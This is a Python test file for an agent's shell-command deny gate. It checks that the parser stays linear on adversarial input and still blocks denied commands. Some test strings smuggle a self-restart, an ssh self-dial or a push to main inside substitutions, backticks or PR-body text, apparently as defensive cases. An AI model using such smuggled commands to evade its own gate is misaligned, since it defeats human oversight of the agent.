        monkeypatch.setattr(walk, "_close_paren_walk", spy)
        assert walk._matching_close_paren("$(echo a) b", 2) == (9, True)
        assert modes == [False]
        modes.clear()
        assert walk._matching_close_paren("$(: ${v:-)}; printf token)", 2) == (26, True)
        assert modes == [False, True]

    @pytest.mark.parametrize(
        "command",
        [
            "git add f && python3 - <<'PY'\n" + "print('a $b \"c\" `d` $(e) f')\n" * 135 + "PY",
            "echo 2>$(e) f\n" * 300,  # a redirect cut by a substitution, every line
        ],
        ids=["heredoc", "redirect-cut-by-substitution"],
    )
    def test_one_walk_reads_each_character_a_bounded_number_of_times(self, monkeypatch, command):
        """With a span on every line, finding each span's close by re-reading the
        text from its start made one walk quadratic: 31 KB of this heredoc took over 10 s."""
        from kiro_crew.security import shell_normalizer_walk as walk

        steps = 0
        real = walk._iter_shell_chars

        def spy(*args, **kwargs):
            nonlocal steps
            for step in real(*args, **kwargs):
                steps += 1
                yield step

        monkeypatch.setattr(walk, "_iter_shell_chars", spy)
        assert is_denied(command) is None
        assert steps < 10 * len(command), (steps, len(command))

    @pytest.mark.parametrize(
        "text",
        [
            "git push origin my-feature > >(X=')' git push origin main)",
            "x $(: ${v:-)}; printf token) y",
            "a $(: # )\nprintf token) b",
            "$(case x in x) printf token;; esac)",
            "echo $'a\\'b' $(x) 'q $(y)' \"$(echo \")\")\"",
            "\\$(x) $$(y) $'$(z)' `a $(b)` <(c) >(d $(e))",
            'echo "${a:-$(b)}" $(c ${d} "$(e)") \'$(f)\' \\\'$(g) $(h',
            _HEREDOC,
        ],
    )
    def test_a_span_resumed_at_its_open_closes_where_a_walk_from_the_start_does(self, text):
        from kiro_crew.security import shell_normalizer_walk as walk

        at = walk._quote_states(text)
        opens = [i + 2 for i in range(len(text)) if text.startswith(("$(", "<(", ">("), i)]
        assert opens
        for open_end in opens:
            resumed = walk._matching_close_paren(text, open_end, at[open_end])
            assert resumed == walk._matching_close_paren(text, open_end), (text, open_end)


class TestS3DirectionSubstitutionCost:
    """The s3 direction reader resolves ``$NAME`` in one pass, one lookup per reference.

    A pattern compiled per assignment, run on every statement, cost the product of
    the two: 1000 assignments and 1000 statements took ~53 s in the gate. The
    cost is asserted structurally, not by timing: ``_substitute`` runs once per
    non-assignment statement, never walks the assignment map, and looks up at most
    one name per ``$`` in the text it reads.
    """

    def test_many_assignments_and_statements_cost_one_lookup_per_reference(self, monkeypatch):
        from kiro_crew.security import s3_direction

        n = 1000
        text = "\n".join(
            [f"V{i}=b{i}" for i in range(n)] + ["true"] * n + ["aws s3 cp s3://$V0/k ./d"]
        )
        calls: list[str] = []
        lookups = [0]

        class _CountingMap(dict):
            def get(self, key, default=None):
                lookups[0] += 1
                return super().get(key, default)

            def __getitem__(self, key):
                lookups[0] += 1
                return super().__getitem__(key)

            def __contains__(self, key):
                lookups[0] += 1
                return super().__contains__(key)

            def _walk(self, *_a):
                raise AssertionError("_substitute walked the assignment map")

            __iter__ = keys = items = values = _walk

        real = s3_direction._substitute

        def _spy(raw: str, assigns: "dict[str, str]", budget: int) -> "str | None":
            calls.append(raw)
            return real(raw, _CountingMap(assigns), budget)

        monkeypatch.setattr(s3_direction, "_substitute", _spy)
        assert s3_direction._reads_all_downloads(text) is True
        assert len(calls) == n + 1
        assert sum(len(raw) for raw in calls) <= len(text)
        assert lookups[0] <= sum(raw.count("$") for raw in calls) == 1


class TestS3DirectionUsesTheLinearMatcher:
    """The s3 direction reader matches the s3 rows with the gate's linear matcher.

    A raw ``re.search`` of those rows backtracks exponentially on a run of flags
    before ``s3`` (about 8x per two more flags), so 20 ``--quiet`` words in a
    statement held the gate for minutes. The cost is asserted structurally, as the
    rest of this file does: every row match goes through
    ``denied_rules._deny_pattern_matches``, and the 20-flag line is read by it.
    """

    LINE = "aws " + "--quiet " * 20 + "not-s3; aws s3 cp --recursive s3://b/key ./out"

    def test_every_row_match_goes_through_the_linear_matcher(self, monkeypatch):
        from kiro_crew.security import s3_direction

        real = s3_direction._deny_pattern_matches
        seen: list[str] = []

        def _spy(pattern: str, text: str, is_regex: bool) -> bool:
            seen.append(text)
            return real(pattern, text, is_regex)

        monkeypatch.setattr(s3_direction, "_deny_pattern_matches", _spy)
        assert s3_direction._reads_all_downloads(self.LINE) is False
        assert any(text.startswith("aws --quiet") for text in seen)


class TestS3DirectionSubstitutionIsCapped:
    """The s3 direction reader caps how much text resolving ``$NAME`` may add.

    A 2000-character value read 2000 times turned a ~6 KB line into ~4 MB before
    the tokenizer ran, and one ``is_denied`` took over 30 s. The cap is the line's
    own length plus a small margin, and never more than the gate's command
    ceiling; past it the reader stops and the deny stands. The cost is asserted on
    the text ``_substitute`` returns, so an uncapped reader fails at once instead
    of hanging in the tokenizer.
    """

    def _spy(self, monkeypatch, cap: int) -> "list[int]":
        from kiro_crew.security import s3_direction

        real = s3_direction._substitute
        produced = [0]

        def _counting(*args):
            out = real(*args)
            produced[0] += len(out or "")
            assert produced[0] <= cap, f"_substitute produced {produced[0]} chars, cap {cap}"
            return out

        monkeypatch.setattr(s3_direction, "_substitute", _counting)
        return produced

    def _cap(self, line: str) -> int:
        from kiro_crew.security import s3_direction
        from kiro_crew.security.paths import MAX_SCANNABLE_COMMAND_CHARS

        return min(len(line) + s3_direction._SUBSTITUTION_MARGIN, MAX_SCANNABLE_COMMAND_CHARS)

    def test_repeated_long_value_stops_at_the_cap_and_keeps_the_deny(self, monkeypatch):
        from kiro_crew.security import s3_direction

        line = "A=" + "a" * 2000 + "; echo " + "$A" * 2000 + "; aws s3 cp s3://b/k ./d"
        produced = self._spy(monkeypatch, self._cap(line))
        assert s3_direction._reads_all_downloads(line) is False
        assert produced[0] <= self._cap(line)

    def test_download_with_a_variable_across_statements_is_still_read(self, monkeypatch):
        from kiro_crew.security import s3_direction

        line = "B=my-bucket; mkdir -p ./d; aws s3 cp s3://$B/key ./d/key && echo done"
        produced = self._spy(monkeypatch, self._cap(line))
        assert s3_direction._reads_all_downloads(line) is True
        assert produced[0] > 0


class TestSshGateBracketWordsAreLinear:
    """The ssh floor's verb gate reads a command's words with ``_gate_words``,
    a plain character walk that keeps a bracket class (``s[s)]h``) inside one word.

    The walk opens a class at a ``[`` and closes it at a ``]``.  A ``[`` while a
    class is already open just reopens it at that point, so each character is
    visited once: a long run of ``[`` with no ``]`` is one linear pass, not a
    quadratic rescan (the old regex kept the gate busy for ~38 s on 40 KiB of
    ``[``).  Asserted by counting character visits, never by timing.
    """

    def test_the_walk_visits_each_character_a_bounded_number_of_times(self):
        from kiro_crew.security import argv_floor_ssh

        # A per-character counter the walk cannot escape: feed a run of ``[``
        # that never closes (the shape that made the old regex quadratic) and a
        # mixed run, and require the visit count to stay within a small constant
        # times the length.  A quadratic rescan would be O(n^2) visits.
        for text in ("echo " + "[" * n for n in (500, 5000, 50000)):
            visits = 0

            class _Counted(str):
                def __iter__(self):
                    nonlocal visits
                    for ch in str.__str__(self):
                        visits += 1
                        yield ch

            argv_floor_ssh._gate_words(_Counted(text), group_brackets=True)
            assert visits <= 2 * len(text), (len(text), visits)
            # Each character lands in at most one word, so the words' total
            # length cannot exceed the input: a rescan that re-appended a
            # character would push this past ``len(text)``.
            words = argv_floor_ssh._gate_words(text, group_brackets=True)
            assert sum(len(w) for w in words) <= len(text), (len(text), words[:2])

    @pytest.mark.parametrize("word", ["s[s)]h", "s[sx]h", "[rs]s*", "s[s]h"])
    def test_a_bracket_class_stays_one_word(self, word):
        from kiro_crew.security import argv_floor_ssh

        assert argv_floor_ssh._gate_words(word, group_brackets=True) == [word]


class TestEscapedBacktickBodyIsReadLinearly:
    """A long double-quoted body with many escaped backticks costs the same as one without.

    A PR body that writes inline code as ``\\`x\\``` holds one escaped backtick per mark.
    No backtick there closes, so each one opened a substitution that ran to the end of
    the text, and the walk read every such remainder as a frame of its own: the frames
    were the body's suffixes, and the self-subcommand floors read them all, so the cost
    grew with the square of the body (about 64 s for ``is_denied`` on 5.5 KB).
    Asserted on interpreter steps, never on a clock.
    """

    _SENTENCE = "The reader calls \\`x\\` once per frame and keeps \\`y\\` in scope. "

    @staticmethod
    def _command(sentence: str, repeats: int) -> str:
        return 'gh pr create --title t --body "' + sentence * repeats + '"'

    def _work(self, text: str) -> int:
        verdicts: "list[bool]" = []
        work = _interpreter_work(lambda: verdicts.append(security._is_self_restart(text)))
        assert verdicts == [False]
        return work

    def test_the_floor_grows_linearly_with_the_body(self):
        security._is_self_restart(self._command(self._SENTENCE, 5))
        sizes = (20, 40, 60)
        work = [self._work(self._command(self._SENTENCE, n)) for n in sizes]
        assert _linear_work(work), f"{work} instructions at {sizes} repeats"

    def test_escaped_backticks_cost_about_what_other_inert_marks_cost(self):
        backtick = self._command(self._SENTENCE, 85)
        assert len(backtick) > 5_000
        quoted = "gh pr create --title t --body '" + self._SENTENCE.replace("\\", "") * 85 + "'"
        dollar = self._command(self._SENTENCE.replace("\\`", "\\$"), 85)
        security._is_self_restart(dollar)
        work = self._work(backtick)
        # The single-quoted spelling takes the same message-value reading.
        ratio = work / self._work(quoted)
        assert ratio <= 1.5, f"escaped backticks cost {ratio:.2f}x single-quoted ones"
        # Escaped dollars open no substitution, so the walk skips the quote check
        # (two character walks, about 2.4x here); the old reading cost about 490x.
        ratio = work / self._work(dollar)
        assert ratio <= 4, f"escaped backticks cost {ratio:.2f}x escaped dollars"

    @pytest.mark.parametrize(
        "cmd",
        [
            # Not a message flag command: escaped backticks keep the quote-blind reading.
            'foo "a \\`x\\` b \\`kirocrew restart"',
            'eval "echo \\`kirocrew restart\\`"',
            # A live backtick in the value, or outside it.
            'gh pr create --title t --body "run `kirocrew restart`"',
            'gh pr create --title t --body "a \\`x\\` b" `kirocrew restart`',
            # Any other backslash keeps the old reading too.
            'gh pr create --title t --body "a \\`x\\` \\\\" `kirocrew restart`',
        ],
    )
    def test_a_self_restart_the_shell_can_run_is_still_denied(self, cmd):
        assert security._is_self_restart(cmd.lower()), cmd
        assert _denied_by(cmd) is not None, cmd

    @pytest.mark.parametrize(
        "cmd",
        [
            # Bash still runs ``$(...)``, ``${...}`` and an unescaped backtick inside
            # double quotes, even when every backslash escapes a backtick.
            'gh pr create --title t --body "\\`x\\` $(kirocrew restart)"',
            'gh pr create --title t --body "\\`x\\` ${a:-$(kirocrew restart)}"',
            'git commit -m "\\`a\\` `kirocrew restart`"',
        ],
    )
    def test_a_live_substitution_beside_escaped_backticks_keeps_the_old_reading(self, cmd):
        # The skip never fires here: the walk still opens substitution bodies.
        assert security._substitution_bodies(cmd, raw_source=True), cmd

    @pytest.mark.parametrize(
        "cmd",
        [
            'gh pr create --title t --body "\\`x\\` $(kirocrew restart)"',
            'gh pr create --title t --body "\\`x\\` ${a:-$(kirocrew restart)}"',
            *named_cases(
                "test_an_ssh_self_dial_beside_escaped_backticks_is_still_denied",
                "cmd",
                [
                    'gh pr create --body "\\`x\\` $(ssh localhost)"',
                    'git commit -m "\\`a\\` `ssh localhost`"',
                ],
            ),
        ],
    )
    def test_a_dollar_substitution_beside_escaped_backticks_is_still_denied(self, cmd):
        assert _denied_by(cmd) is not None, cmd

    def test_the_body_of_a_message_flag_value_opens_no_substitution(self):
        cmd = 'gh pr create --title t --body "run \\`kirocrew restart\\` after \\`x\\`"'
        assert security._substitution_bodies(cmd, raw_source=True) == []
        assert not security._is_self_restart(cmd.lower())
        assert _denied_by(cmd) is None


class TestHeredocResetSkippedWithoutHeredoc:
    """The additive here-document quote-reset is a SECOND reading. Both the self floor
    (``_self_tokens``) and the ssh floor guard it on a ``<<`` being present, so a
    command with no here-document takes the single as-written path and the reset helper
    is never invoked -- the common case keeps its linear, single-reading cost."""

    def test_reset_helper_not_invoked_without_a_heredoc(self, monkeypatch):
        from kiro_crew.security import shell_normalizer

        calls = Counter()
        real = shell_normalizer._heredoc_body_quotes_literal

        def _counting(command):
            calls["n"] += 1
            return real(command)

        monkeypatch.setattr(shell_normalizer, "_heredoc_body_quotes_literal", _counting)

        # No ``<<`` substring anywhere: self, ssh, push and rm commands all take the
        # single as-written reading, so the second reading is never computed.
        for cmd in (
            f"{_NAME} restart",
            "ssh -p 22 localhost id",
            "git push origin feature",
            "rm -rf ./build",
            "cat file.txt | grep x",
        ):
            is_denied(cmd)
        assert calls["n"] == 0

        # A here-document IS present: the second reading runs at least once.
        calls.clear()
        is_denied(f"bash <<'EOF'\n# '\n{_NAME} restart\necho \"it's\"\nEOF")
        assert calls["n"] >= 1
